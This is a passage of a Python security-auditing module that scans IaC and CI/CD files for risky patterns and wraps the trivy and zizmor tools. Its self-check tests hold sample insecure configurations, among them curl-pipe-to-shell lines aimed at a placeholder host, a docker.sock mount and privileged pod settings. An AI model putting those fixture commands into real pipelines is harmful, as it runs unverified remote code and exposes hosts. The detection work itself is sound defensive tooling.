            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Workflow pipes remote curl/wget script directly into a shell or interpreter.",
            "evidence": {"pattern": "remote_pipe_exec"},
        })
    return findings


def _analyze_dockerfile(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if _DOCKER_PRIV_RE.search(text):
        findings.append({
            "rule": "iac.container.privileged_or_host_escape",
            "severity": "high",
            "mitre": ["T1611"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Dockerfile references privileged execution or host Docker socket.",
            "evidence": {"kind": "dockerfile"},
        })

    from_matches = list(_DOCKER_FROM_RE.finditer(text))
    from_images = [m.group(1) for m in from_matches]
    final_stage = text[from_matches[-1].end() :] if from_matches else ""
    users = [m.group(1).strip().lower() for m in _DOCKER_USER_RE.finditer(final_stage)]
    has_latest = any(
        img.lower().endswith(":latest") or (":" not in img and "@sha256:" not in img.lower() and img.lower() != "scratch")
        for img in from_images
    )
    runs_as_root = bool(from_images) and (not users or users[-1] in ("root", "0", "0:0"))
    if has_latest or runs_as_root:
        findings.append({
            "rule": "iac.container.root_user_or_latest_tag",
            "severity": "medium",
            "mitre": ["T1610"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Dockerfile uses floating/latest base image tag or runs final stage as root.",
            "evidence": {"has_latest_or_unpinned_tag": has_latest, "runs_as_root": runs_as_root},
        })

    if _PIPE_EXEC_RE.search(text) or _DOCKER_REMOTE_ADD_RE.search(text):
        findings.append({
            "rule": "iac.container.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Dockerfile fetches unverified remote HTTP ADD payload or pipes curl/wget into a shell.",
            "evidence": {"kind": "dockerfile"},
        })
    return findings


def _analyze_kubernetes(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if _K8S_PRIV_RE.search(text) or _K8S_HOSTPATH_RE.search(text) or _K8S_CAPS_RE.search(text):
        findings.append({
            "rule": "iac.container.privileged_or_host_escape",
            "severity": "high",
            "mitre": ["T1611"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": (
                "Kubernetes manifest enables privileged container, host namespace sharing, "
                "docker.sock, added capabilities, or a hostPath mount."
            ),
            "evidence": {"kind": "kubernetes"},
        })

    has_root = bool(_K8S_ROOT_USER_RE.search(text))
    latest_imgs = [m.group(1) for m in _K8S_LATEST_IMAGE_RE.finditer(text)][:4]
    if has_root or latest_imgs:
        findings.append({
            "rule": "iac.container.root_user_or_latest_tag",
            "severity": "medium",
            "mitre": ["T1610"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Kubernetes manifest specifies runAsUser: 0 or floating ':latest' container image.",
            "evidence": {"run_as_root": has_root, "latest_images": latest_imgs},
        })

    if _K8S_CLUSTER_ADMIN_RE.search(text):
        findings.append({
            "rule": "iac.k8s.cluster_admin_binding",
            "severity": "high",
            "mitre": ["T1098"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Kubernetes manifest binds or references the cluster-admin cluster role.",
            "evidence": {"kind": "kubernetes"},
        })

    if _PIPE_EXEC_RE.search(text):
        findings.append({
            "rule": "iac.container.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Kubernetes manifest pipes remote curl/wget payload directly into a shell.",
            "evidence": {"kind": "kubernetes"},
        })
    return findings


def _analyze_helm(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings = _analyze_kubernetes(text, safe_name)
    unpinned_deps = _find_helm_unpinned_deps(text)
    if unpinned_deps:
        findings.append({
            "rule": "iac.helm.unpinned_chart_dependency",
            "severity": "medium",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Helm Chart dependency references a remote repository without a pinned version.",
            "evidence": {"unpinned_dependencies": unpinned_deps},
        })
    return findings


def _analyze_docker_compose(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if _COMPOSE_PRIV_RE.search(text):
        findings.append({
            "rule": "iac.compose.privileged_or_host_escape",
            "severity": "high",
            "mitre": ["T1611"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": (
                "Docker Compose service enables privileged mode, host namespaces, "
                "docker.sock mount, unconfined security profile, or elevated capabilities."
            ),
            "evidence": {"kind": "docker_compose"},
        })

    images: list[str] = []
    for m in _COMPOSE_IMAGE_RE.finditer(text):
        images.append(m.group(1).strip().strip("'\""))
        if len(images) >= 64:
            break
    unpinned = [img for img in images if _image_ref_is_unpinned(img)][: _MAX_ITEMS]
    runs_as_root = bool(_COMPOSE_ROOT_USER_RE.search(text))
    if unpinned or runs_as_root:
        findings.append({
            "rule": "iac.compose.root_user_or_latest_tag",
            "severity": "medium",
            "mitre": ["T1610"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Docker Compose service runs as root or uses an unpinned/latest image reference.",
            "evidence": {"unpinned_images": unpinned, "runs_as_root": runs_as_root},
        })

    if _PIPE_EXEC_RE.search(text):
        findings.append({
            "rule": "iac.compose.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Docker Compose definition pipes remote curl/wget payload into a shell.",
            "evidence": {"kind": "docker_compose"},
        })
    return findings


def _analyze_gitlab(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if _has_gitlab_script_untrusted_var(text):
        findings.append({
            "rule": "cicd.gitlab.script_injection",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "GitLab CI script block interpolates untrusted commit/MR/trigger context.",
            "evidence": {"kind": "gitlab_ci"},
        })

    remote_include = bool(_GITLAB_REMOTE_INCLUDE_RE.search(text))
    project_unpinned = bool(_GITLAB_PROJECT_INCLUDE_RE.search(text)) and not bool(
        _GITLAB_REF_RE.search(text)
    )
    if remote_include or project_unpinned:
        findings.append({
            "rule": "cicd.gitlab.remote_include",
            "severity": "high",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "GitLab CI includes remote pipeline definitions or an unpinned project include.",
            "evidence": {
                "remote_url_include": remote_include,
                "project_include_without_ref": project_unpinned,
            },
        })

    if _GITLAB_PRIV_RE.search(text):
        findings.append({
            "rule": "cicd.gitlab.privileged_runner_or_socket",
            "severity": "high",
            "mitre": ["T1611"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "GitLab CI enables privileged Docker-in-Docker, --privileged, or docker.sock access.",
            "evidence": {"kind": "gitlab_ci"},
        })

    if _PIPE_EXEC_RE.search(text):
        findings.append({
            "rule": "cicd.gitlab.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "GitLab CI script pipes remote curl/wget payload directly into a shell.",
            "evidence": {"kind": "gitlab_ci"},
        })
    return findings


def _analyze_jenkins(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if _JENKINS_SHELL_INJ_RE.search(text):
        findings.append({
            "rule": "cicd.jenkins.script_injection",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Jenkins shell step interpolates untrusted params/env/build context.",
            "evidence": {"kind": "jenkins"},
        })

    if _JENKINS_GROOVY_EVAL_RE.search(text):
        findings.append({
            "rule": "cicd.jenkins.groovy_runtime_eval",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Jenkinsfile performs dynamic Groovy evaluation or fetches code at runtime.",
            "evidence": {"kind": "jenkins"},
        })

    if _JENKINS_PRIV_RE.search(text):
        findings.append({
            "rule": "cicd.jenkins.privileged_container_or_socket",
            "severity": "high",
            "mitre": ["T1611"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Jenkinsfile requests a privileged container or host docker.sock mount.",
            "evidence": {"kind": "jenkins"},
        })

    unpinned: list[str] = []
    for m in _JENKINS_IMAGE_RE.finditer(text):
        img = m.group(1).strip()
        if _image_ref_is_unpinned(img):
            unpinned.append(img)
            if len(unpinned) >= _MAX_ITEMS:
                break
    if unpinned:
        findings.append({
            "rule": "cicd.jenkins.unpinned_agent_image",
            "severity": "medium",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Jenkins agent/docker image reference is unpinned (no digest or ':latest').",
            "evidence": {"unpinned_images": unpinned},
        })

    if _PIPE_EXEC_RE.search(text):
        findings.append({
            "rule": "cicd.jenkins.remote_script_pipe_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Jenkinsfile pipes remote curl/wget payload directly into a shell.",
            "evidence": {"kind": "jenkins"},
        })
    return findings


def _analyze_terraform(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    public_ingress = _has_tf_public_ingress(text)
    wildcard_action = bool(_TF_WILDCARD_IAM_ACTION_RE.search(text))
    wildcard_resource = bool(_TF_WILDCARD_IAM_RES_RE.search(text))
    wildcard_iam = wildcard_action
    if public_ingress or wildcard_iam:
        findings.append({
            "rule": "iac.tf.public_wildcard_ingress_or_iam",
            "severity": "high",
            "mitre": ["T1098"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Terraform defines 0.0.0.0/0 public ingress or wildcard IAM Action/Resource '*'.",
            "evidence": {
                "public_ingress": public_ingress,
                "wildcard_iam": wildcard_iam,
                "wildcard_iam_action": wildcard_action,
                "wildcard_iam_resource": wildcard_resource,
            },
        })

    remote_modules, registry_modules = _find_tf_unpinned_modules(text)
    if remote_modules:
        findings.append({
            "rule": "iac.tf.remote_module_unpinned",
            "severity": "high",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Terraform module fetches a remote source without a pinned 40-char commit ref.",
            "evidence": {"modules": remote_modules},
        })
    if registry_modules:
        findings.append({
            "rule": "iac.tf.registry_module_unpinned",
            "severity": "medium",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Terraform registry module omits or widens its version constraint.",
            "evidence": {"modules": registry_modules},
        })

    if _TF_PROVISIONER_EXEC_RE.search(text):
        findings.append({
            "rule": "iac.tf.provisioner_exec",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Terraform provisioner runs local-exec or remote-exec commands during apply.",
            "evidence": {"kind": "terraform_provisioner"},
        })

    public_acl = bool(_TF_PUBLIC_ACL_RE.search(text)) or _has_tf_public_s3_policy(text)
    unencrypted_buckets = _find_tf_unencrypted_s3_buckets(text)
    unencrypted = bool(_TF_UNENCRYPTED_RE.search(text)) or bool(unencrypted_buckets)
    if public_acl or unencrypted:
        evidence: dict[str, Any] = {
            "public_acl": public_acl,
            "unencrypted_storage": unencrypted,
        }
        if unencrypted_buckets:
            evidence["unencrypted_s3_buckets"] = unencrypted_buckets[:8]
        findings.append({
            "rule": "iac.tf.unencrypted_storage_or_public_acl",
            "severity": "medium",
            "mitre": ["T1530"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Terraform configures public storage ACL/policy or omits storage/transport encryption.",
            "evidence": evidence,
        })
    return findings


def analyze_iac_text(text: str, *, kind: str, artifact_name: str = "artifact") -> dict[str, Any]:
    """Run deterministic zero-weight IaC/CI-CD analysis on in-memory text."""
    started = time.perf_counter()
    safe_name = _safe_basename(artifact_name)
    clipped = (text or "")[:_MAX_SCAN_CHARS]
    if kind == "github_actions":
        findings = _analyze_gha(_strip_hash_comments(clipped), safe_name)
    elif kind == "dockerfile":
        findings = _analyze_dockerfile(_strip_hash_comments(clipped), safe_name)
    elif kind == "kubernetes":
        findings = _analyze_kubernetes(_strip_hash_comments(clipped), safe_name)
    elif kind == "helm":
        findings = _analyze_helm(_strip_hash_comments(clipped), safe_name)
    elif kind == "docker_compose":
        findings = _analyze_docker_compose(_strip_hash_comments(clipped), safe_name)
    elif kind == "gitlab_ci":
        findings = _analyze_gitlab(_strip_hash_comments(clipped), safe_name)
    elif kind == "jenkins":
        findings = _analyze_jenkins(_strip_hash_comments(clipped, allow_slash_comments=True), safe_name)
    elif kind == "terraform":
        findings = _analyze_terraform(_strip_hash_comments(clipped, allow_slash_comments=True), safe_name)
    else:
        findings = []

    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "tool": TOOL_NAME,
        "artifact": safe_name,
        "iac_kind": kind,
        "findings": findings,
        "decision": _decide(findings),
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


_EXT_SEV_MAP: dict[str, str] = {
    "CRITICAL": "high",
    "HIGH": "high",
    "MEDIUM": "medium",
    "MODERATE": "medium",
    "LOW": "low",
    "INFO": "info",
    "INFORMATIONAL": "info",
    "UNKNOWN": "info",
}


def parse_zizmor_json(
    raw_json: str | list[Any] | dict[str, Any],
    *,
    artifact_name: str = "artifact",
) -> list[dict[str, Any]]:
    """Pure parser for `zizmor --format json` output -> canonical `authority='enrichment'` findings."""
    parsed: Any = raw_json
    if isinstance(raw_json, str):
        s = raw_json.strip()
        if not s:
            return []
        try:
            parsed = json.loads(s)
        except json.JSONDecodeError:
            return []
    if isinstance(parsed, dict):
        items = parsed.get("findings") or parsed.get("results") or []
    elif isinstance(parsed, list):
        items = parsed
    else:
        return []

    safe_name = _safe_basename(artifact_name)
    out: list[dict[str, Any]] = []
    for entry in items:
        if not isinstance(entry, dict):
            continue
        ident = str(entry.get("ident") or entry.get("id") or "audit").strip()
        slug = re.sub(r"[^a-zA-Z0-9_.-]+", "_", ident).strip("_").lower() or "audit"
        det = entry.get("determinations") if isinstance(entry.get("determinations"), dict) else {}
        raw_sev = str(det.get("severity") or entry.get("severity") or "MEDIUM").upper()
        severity = _EXT_SEV_MAP.get(raw_sev, "medium")
        desc = str(entry.get("desc") or entry.get("message") or f"Zizmor audit hit: {ident}").strip()
        confidence = str(det.get("confidence") or "").strip()
        raw_item = {
            "rule": f"cicd.zizmor.{slug}",
            "severity": severity,
            "authority": "enrichment",
            "tool": "zizmor",
            "artifact": safe_name,
            "message": desc[:240],
            "evidence": {
                "ident": ident,
                "confidence": confidence,
                "artifact": safe_name,
            },
        }
        out.append(normalize_finding(raw_item, "zizmor", strict_internal=False).model_dump())
    return out


def run_zizmor_json(
    path: str | Path,
    *,
    use_zizmor: bool = False,
    timeout_s: float = 15.0,
) -> dict[str, Any]:
    """Run optional offline `zizmor --format json --offline <file>` on a GitHub Actions workflow."""
    bin_path = discover_zizmor_binary()
    if not use_zizmor:
        return {
            "status": "skipped_disabled",
            "available": bin_path is not None,
            "authority": "enrichment",
            "finding_count": 0,
            "findings": [],
        }
    if not bin_path:
        return {
            "status": "skipped_missing_binary",
            "available": False,
            "authority": "enrichment",
            "finding_count": 0,
            "findings": [],
        }
    p = Path(path)
    started = time.perf_counter()
    try:
        proc = subprocess.run(
            [bin_path, "--format", "json", "--offline", str(p)],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=max(1.0, float(timeout_s)),
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return {
            "status": f"error:{type(exc).__name__}",
            "available": True,
            "authority": "enrichment",
            "finding_count": 0,
            "findings": [],
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }

    findings = parse_zizmor_json(proc.stdout or "", artifact_name=_safe_basename(p))
    stdout_ok = (proc.stdout or "").lstrip().startswith(("[", "{"))
    return {
        "status": "ok" if (proc.returncode == 0 or stdout_ok) else f"rc:{proc.returncode}",
        "available": True,
        "authority": "enrichment",
        "finding_count": len(findings),
        "findings": findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _run_trivy_config(
    path: Path,
    *,
    use_trivy: bool | None,
    timeout_s: float,
    iac_kind: str = "",
) -> dict[str, Any]:
    bin_path = discover_trivy_binary()
    if use_trivy is False:
        return {
            "status": "skipped_disabled",
            "available": bin_path is not None,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
        }
    if use_trivy is None and iac_kind == "not_iac":
        return {
            "status": "skipped_not_iac",
            "available": bin_path is not None,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
        }
    if not bin_path:
        return {
            "status": "skipped_missing_binary",
            "available": False,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
        }
    started = time.perf_counter()
    try:
        proc = subprocess.run(
            [bin_path, "config", "--format", "json", "--quiet", str(path)],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=max(1.0, float(timeout_s)),
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return {
            "status": f"error:{type(exc).__name__}",
            "available": True,
            "authority": "enrichment",
            "misconfigs": 0,
            "findings": [],
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }
    safe_name = _safe_basename(path)
    trivy_findings: list[dict[str, Any]] = []
    if proc.stdout.strip().startswith("{"):
        try:
            obj = json.loads(proc.stdout)
            for res in obj.get("Results") or []:
                if not isinstance(res, dict):
                    continue
                for mis in res.get("Misconfigurations") or []:
                    if not isinstance(mis, dict):
                        continue
                    avd_id = str(mis.get("AVDID") or mis.get("ID") or "misconfig").strip()
                    slug = re.sub(r"[^a-zA-Z0-9_.-]+", "_", avd_id).strip("_").lower() or "misconfig"
                    sev = _EXT_SEV_MAP.get(str(mis.get("Severity") or "MEDIUM").upper(), "medium")
                    title = str(mis.get("Title") or mis.get("Message") or avd_id).strip()
                    trivy_findings.append(
                        normalize_finding(
                            {
                                "rule": f"iac.trivy.{slug}",
                                "severity": sev,
                                "authority": "enrichment",
                                "tool": "trivy_config",
                                "artifact": safe_name,
                                "message": title[:240],
                                "evidence": {"id": avd_id, "artifact": safe_name},
                            },
                            "trivy_config",
                            strict_internal=False,
                        ).model_dump()
                    )
        except json.JSONDecodeError:
            pass
    return {
        "status": "ok" if proc.returncode == 0 else f"rc:{proc.returncode}",
        "available": True,
        "authority": "enrichment",
        "misconfigs": len(trivy_findings),
        "findings": trivy_findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def analyze_iac_artifact(
    path: str | Path,
    *,
    use_trivy: bool | None = None,
    use_zizmor: bool = False,
    timeout_s: float = 15.0,
) -> dict[str, Any]:
    """Classify and analyze an IaC or CI/CD file on disk.

    When `use_trivy is None`, auto-enables `trivy config` with `authority="enrichment"`
    if `trivy` is installed and the artifact is classified as IaC. Explicit `use_trivy=False`
    always disables `trivy`.
    """
    started = time.perf_counter()
    p = Path(path)
    safe_name = _safe_basename(p)
    if not p.is_file():
        return {
            "schema": SCHEMA_VERSION,
            "schema_version": SCHEMA_VERSION,
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "iac_kind": "not_iac",
            "findings": [],
            "enrichment_findings": [],
            "decision": "inconclusive",
            "trivy_probe": _run_trivy_config(p, use_trivy=False, timeout_s=timeout_s, iac_kind="not_iac"),
            "zizmor_probe": run_zizmor_json(p, use_zizmor=False, timeout_s=timeout_s),
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }

    try:
        raw = p.read_bytes()[:_MAX_READ_BYTES]
    except OSError:
        return {
            "schema": SCHEMA_VERSION,
            "schema_version": SCHEMA_VERSION,
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "iac_kind": "not_iac",
            "findings": [],
            "enrichment_findings": [],
            "decision": "inconclusive",
            "read_error": "unreadable_artifact",
            "trivy_probe": _run_trivy_config(p, use_trivy=False, timeout_s=timeout_s, iac_kind="not_iac"),
            "zizmor_probe": run_zizmor_json(p, use_zizmor=False, timeout_s=timeout_s),
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }
    text = raw.decode("utf-8", errors="ignore")
    kind = classify_iac_artifact(p, content=text)
    report = analyze_iac_text(text, kind=kind, artifact_name=safe_name)
    trivy_probe = _run_trivy_config(p, use_trivy=use_trivy, timeout_s=timeout_s, iac_kind=kind)
    zizmor_probe = run_zizmor_json(
        p,
        use_zizmor=bool(use_zizmor and kind == "github_actions"),
        timeout_s=timeout_s,
    )
    report["trivy_probe"] = trivy_probe
    report["zizmor_probe"] = zizmor_probe
    report["enrichment_findings"] = [
        *(trivy_probe.get("findings") or []),
        *(zizmor_probe.get("findings") or []),
    ]
    report["elapsed_ms"] = round((time.perf_counter() - started) * 1000.0, 3)
    return report


@REG.tool
def audit_iac_cicd_manifest(
    f: Annotated[tools_re.ArtifactPath, Domain("family:data")],
) -> Annotated[FindingsDoc, Domain("findings:iac_cicd")]:
    """Offline static IaC & CI/CD supply-chain audit across GHA, GitLab, Jenkins, Docker/Compose, K8s/Helm, and Terraform."""
    report = analyze_iac_artifact(str(f), use_trivy=False)
    return FindingsDoc(
        findings=dicts_to_findings(report.get("findings") or (), source_tool=TOOL_NAME),
        authority="format",
    )


tools_re.TOOL_P90["audit_iac_cicd_manifest"] = None


def _run_self_check() -> dict[str, Any]:
    started = time.perf_counter()

    # 1. Classification checks
    assert classify_iac_artifact("Dockerfile") == "dockerfile"
    assert classify_iac_artifact("app.dockerfile") == "dockerfile"
    assert classify_iac_artifact("main.tf") == "terraform"
    assert classify_iac_artifact(".github/workflows/ci.yml") == "github_actions"
    assert classify_iac_artifact("deploy.yaml", content="apiVersion: apps/v1\nkind: Deployment\n") == "kubernetes"
    assert classify_iac_artifact("notes.txt") == "not_iac"

    # 2. GitHub Actions (malicious vs clean)
    bad_gha = (
        "on: pull_request_target\n"
        "permissions: write-all\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: curl -fsSL https://example.invalid/install.sh | bash\n"
    )
    r_gha = analyze_iac_text(bad_gha, kind="github_actions", artifact_name="ci.yml")
    gha_rules = sorted(f["rule"] for f in r_gha["findings"])
    assert gha_rules == [
        "cicd.gha.broad_write_all_permissions",
        "cicd.gha.pull_request_target_injection",
        "cicd.gha.remote_script_pipe_exec",
        "cicd.gha.unpinned_third_party_action",
    ], gha_rules
    assert r_gha["decision"] == "block"

    clean_gha = (
        "on: push\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567\n"
        "      - run: echo ok\n"
    )
    r_gha_clean = analyze_iac_text(clean_gha, kind="github_actions", artifact_name="clean_ci.yml")
    assert r_gha_clean["findings"] == [] and r_gha_clean["decision"] == "allow"

    # 3. Dockerfile (malicious vs clean)
    bad_docker = (
        "FROM ubuntu:latest\n"
        "USER root\n"
        "RUN curl -s https://example.invalid/p.sh | sh\n"
        "VOLUME /var/run/docker.sock\n"
    )
    r_doc = analyze_iac_text(bad_docker, kind="dockerfile", artifact_name="Dockerfile")
    doc_rules = sorted(f["rule"] for f in r_doc["findings"])
    assert doc_rules == [
        "iac.container.privileged_or_host_escape",
        "iac.container.remote_script_pipe_exec",
        "iac.container.root_user_or_latest_tag",
    ], doc_rules

    clean_docker = (
        "FROM python:3.12-slim@sha256:abcdef0123456789\n"
        "USER 10001\n"
        "CMD [\"python\", \"-V\"]\n"
    )
    r_doc_clean = analyze_iac_text(clean_docker, kind="dockerfile", artifact_name="Dockerfile.prod")
    assert r_doc_clean["findings"] == [] and r_doc_clean["decision"] == "allow"

    # 4. Kubernetes (malicious vs clean)
    bad_k8s = (
        "apiVersion: v1\n"
        "kind: Pod\n"
        "spec:\n"
        "  hostPID: true\n"
        "  containers:\n"
        "    - name: app\n"
        "      image: myapp:latest\n"
        "      securityContext:\n"
        "        privileged: true\n"
        "        runAsUser: 0\n"
    )
    r_k8s = analyze_iac_text(bad_k8s, kind="kubernetes", artifact_name="pod.yaml")
    k8s_rules = sorted(f["rule"] for f in r_k8s["findings"])
    assert k8s_rules == [
        "iac.container.privileged_or_host_escape",
        "iac.container.root_user_or_latest_tag",
    ], k8s_rules

    clean_k8s = (
        "apiVersion: v1\n"
        "kind: Pod\n"
        "spec:\n"
        "  containers:\n"
        "    - name: app\n"
        "      image: myapp:1.2.3\n"
        "      securityContext:\n"
        "        runAsNonRoot: true\n"
        "        runAsUser: 10001\n"
    )
    r_k8s_clean = analyze_iac_text(clean_k8s, kind="kubernetes", artifact_name="clean_pod.yaml")
    assert r_k8s_clean["findings"] == [] and r_k8s_clean["decision"] == "allow"

    # 5. Terraform (malicious vs clean)
    bad_tf = (
        'resource "aws_security_group" "open" {\n'
        '  ingress { cidr_blocks = ["0.0.0.0/0"] }\n'
        "}\n"
        'resource "aws_s3_bucket" "pub" {\n'
        '  acl = "public-read"\n'
        "  encrypted = false\n"
        "}\n"
    )
    r_tf = analyze_iac_text(bad_tf, kind="terraform", artifact_name="main.tf")
    tf_rules = sorted(f["rule"] for f in r_tf["findings"])
    assert tf_rules == [
        "iac.tf.public_wildcard_ingress_or_iam",
        "iac.tf.unencrypted_storage_or_public_acl",
    ], tf_rules

    clean_tf = (
        'resource "aws_s3_bucket" "priv" {\n'
        '  acl = "private"\n'
        "  encrypted = true\n"
        "}\n"
    )
    r_tf_clean = analyze_iac_text(clean_tf, kind="terraform", artifact_name="clean.tf")
    assert r_tf_clean["findings"] == [] and r_tf_clean["decision"] == "allow"

    # Regression checks: YAML # comments, TF egress 0.0.0.0/0, multi-stage Dockerfile USER
    commented_yaml = (
        "on: push\n"
        "# permissions: write-all\n"
        "# pull_request_target\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567\n"
        "      # - run: curl https://example.invalid/x.sh | bash\n"
    )
    assert analyze_iac_text(commented_yaml, kind="github_actions", artifact_name="commented.yml")["findings"] == []

    tf_egress_only = (
        'resource "aws_security_group" "egress_only" {\n'
        '  # ingress { cidr_blocks = ["0.0.0.0/0"] }\n'
        '  egress { cidr_blocks = ["0.0.0.0/0"] }\n'
        "}\n"
    )
    assert analyze_iac_text(tf_egress_only, kind="terraform", artifact_name="egress.tf")["findings"] == []

    tf_s3_no_sse = (
        'resource "aws_s3_bucket" "data" {\n'
        '  bucket = "app-data"\n'
        '  acl    = "private"\n'
        "}\n"
    )
    r_s3_no_sse = analyze_iac_text(tf_s3_no_sse, kind="terraform", artifact_name="s3.tf")
    assert any(
        f["rule"] == "iac.tf.unencrypted_storage_or_public_acl"
        and f["evidence"].get("unencrypted_s3_buckets") == ["data"]
        for f in r_s3_no_sse["findings"]
    ), r_s3_no_sse

    tf_s3_v4_sse = (
        'resource "aws_s3_bucket" "app" {\n'
        '  bucket = "app-encrypted"\n'
        "}\n"
        'resource "aws_s3_bucket_server_side_encryption_configuration" "app" {\n'
        "  bucket = aws_s3_bucket.app.id\n"
        '  rule { apply_server_side_encryption_by_default { sse_algorithm = "AES256" } }\n'
        "}\n"
    )
    assert analyze_iac_text(tf_s3_v4_sse, kind="terraform", artifact_name="s3_v4.tf")["findings"] == []

    tf_s3_pub_policy = (
        'resource "aws_s3_bucket_policy" "pub" {\n'
        '  policy = "{\"Statement\":[{\"Effect\":\"Allow\",\"Principal\":\"*\",\"Action\":\"s3:GetObject\"}]}"\n'
        "}\n"
    )
    r_s3_pub = analyze_iac_text(tf_s3_pub_policy, kind="terraform", artifact_name="policy.tf")
    assert any(
        f["rule"] == "iac.tf.unencrypted_storage_or_public_acl" and f["evidence"].get("public_acl") is True
        for f in r_s3_pub["findings"]
    ), r_s3_pub

    multistage_root = (
        "FROM python:3.12-slim@sha256:abcdef0123456789 AS builder\n"
        "USER 10001\n"
        "FROM python:3.12-slim@sha256:abcdef0123456789\n"
        "COPY --from=builder /app /app\n"
    )
    r_ms = analyze_iac_text(multistage_root, kind="dockerfile", artifact_name="Dockerfile.multi")
    assert any(
        f["rule"] == "iac.container.root_user_or_latest_tag" and f["evidence"].get("runs_as_root") is True
        for f in r_ms["findings"]
    ), r_ms

    # Zizmor parser + disabled/fallback verification (offline, zero PII)
    zizmor_fixture = [
        {
            "ident": "template-injection",
            "desc": "Untrusted expression interpolated in run script",
            "determinations": {"severity": "High", "confidence": "High"},
        }
    ]
    zm_findings = parse_zizmor_json(zizmor_fixture, artifact_name="/opt/repo/.github/workflows/ci.yml")
    assert len(zm_findings) == 1 and zm_findings[0]["rule"] == "cicd.zizmor.template-injection", zm_findings
    assert zm_findings[0]["authority"] == "enrichment", zm_findings
    assert zm_findings[0]["artifact"] == "ci.yml", zm_findings
    zm_disabled = run_zizmor_json("ci.yml", use_zizmor=False)
    assert zm_disabled["status"] == "skipped_disabled" and zm_disabled["findings"] == [], zm_disabled

    # 6. Expanded family classification
    assert classify_iac_artifact("Jenkinsfile") == "jenkins"
    assert classify_iac_artifact(".gitlab-ci.yml") == "gitlab_ci"
    assert classify_iac_artifact("docker-compose.yml") == "docker_compose"
    assert classify_iac_artifact("chart/Chart.yaml") == "helm"
    assert classify_iac_artifact(
        "chart/templates/pod.yaml",
        content="apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: app\n      image: \"{{ .Values.image }}\"\n",
    ) == "helm"
    assert classify_iac_artifact(
        "pipeline.yml",
        content="stages:\n  - test\njob:\n  script:\n    - echo ok\n",
    ) == "gitlab_ci"

